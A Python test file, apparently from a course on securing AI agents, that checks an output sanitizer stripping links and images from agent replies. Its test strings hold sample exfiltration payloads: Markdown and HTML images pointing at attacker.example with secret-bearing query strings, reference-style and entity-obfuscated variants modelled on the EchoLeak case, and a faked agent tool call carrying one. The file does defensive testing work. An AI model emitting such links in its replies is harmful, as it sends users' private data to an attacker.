"""Securing AI agents, Day 4: what the agent writes can't carry data out (agentlab/sec/output.py)."""
from agentlab import fake
from agentlab.fake import FakeClient
from agentlab.sec import output
from agentlab.sec.harden import secure_triage

from .helpers import settings, store

EVIL = "attacker.example"


def test_only_https_links_to_allowed_hosts_pass():
    ok = output.host_allowed
    assert ok("https://help.quillbox.example/sync") and ok("https://quillbox.example/")
    assert not ok("http://help.quillbox.example/sync")                    # not https
    assert not ok("https://quillbox.example.attacker.example/x")          # the allowed name as a prefix
    assert not ok("https://quillbox.example@attacker.example/x")          # credentials part hides the real host
    assert not ok("https://evilquillbox.example/")                        # suffix without a dot
    assert not ok("javascript:alert(1)") and not ok("data:image/png;base64,AAAA")


def test_images_are_removed_wherever_they_point():
    for body in (f"Hi ![s](https://{EVIL}/p.png?d=SECRET) there",
                 "Hi ![s](https://help.quillbox.example/logo.png) there",
                 f'Hi <img src="https://{EVIL}/i.gif?d=SECRET"> there'):
        clean, removed = output.sanitize_markdown(body)
        assert "SECRET" not in clean and "img" not in clean and "![" not in clean and removed, body
        assert clean.startswith("Hi ") and clean.endswith(" there")


def test_reference_style_images_and_links_are_removed():
    """The EchoLeak shape: reference-style Markdown slipped past Microsoft's link redaction."""
    body = f"See ![logo][r] and [the guide][g].\n\n[r]: https://{EVIL}/l.png?d=SECRET\n[g]: https://{EVIL}/guide"
    clean, _ = output.sanitize_markdown(body)
    assert EVIL not in clean and "SECRET" not in clean and "the guide" in clean


def test_links_keep_their_text_and_lose_an_untrusted_target():
    clean, removed = output.sanitize_markdown(f"Read [the fix](https://{EVIL}/fix?u=ana) or [our guide](https://help.quillbox.example/sync).")
    assert clean == "Read the fix or [our guide](https://help.quillbox.example/sync)."
    assert any(EVIL in r for r in removed)


def test_bare_and_angle_bracket_urls_to_other_hosts_are_removed():
    clean, _ = output.sanitize_markdown(f"Go to https://{EVIL}/x?d=1 or <https://{EVIL}/y> or https://help.quillbox.example/ok")
    assert EVIL not in clean and "https://help.quillbox.example/ok" in clean


def test_commonmark_tricks_do_not_bring_an_image_back():
    """Shortcut images, a destination on the next line, and an HTML entity that hides the real host."""
    for body in ("![status]\n\n[status]: https://attacker.example&sol;.quillbox.example/p.png?d=S",
                 "![status]\n\n[status]:\n//attacker.example/p.png?d=S",
                 "Hi ![a][] there"):
        clean, _ = output.sanitize_markdown(body)
        assert "attacker" not in clean and "![" not in clean, body
    clean, _ = output.sanitize_markdown("[reset](https://attacker.example&sol;.quillbox.example/x)")
    assert clean == "reset"


def test_an_allowed_autolink_survives():
    clean, removed = output.sanitize_markdown("See <https://help.quillbox.example/x> for steps.")
    assert clean == "See <https://help.quillbox.example/x> for steps." and removed == []


def test_escalation_text_loses_bare_domains_too():
    text, removed = output.strip_urls("see attacker.example/v?d=DATA or www.attacker.example, e.g. now")
    assert "attacker" not in text and "e.g. now" in text and len(removed) == 2


def test_the_stored_reply_is_sanitized():
    t = {"id": "T-7201", "from": "ana@northpeak.example", "subject": "Hi", "body": "Hi"}
    body = f"Thanks!\n\n![x](https://{EVIL}/p?d=1)"
    s = store()
    _, box = secure_triage(t, settings(), client=FakeClient([fake.tool("draft_reply", ticket_id="T-7201", body=body),
                                                              fake.text("ok")]), store=s)
    stored = s.db.execute("SELECT body FROM replies WHERE ticket_id='T-7201'").fetchone()["body"]
    assert EVIL not in stored and stored.startswith("Thanks!")
    assert any("draft_reply: removed image" in e for e in box.events)
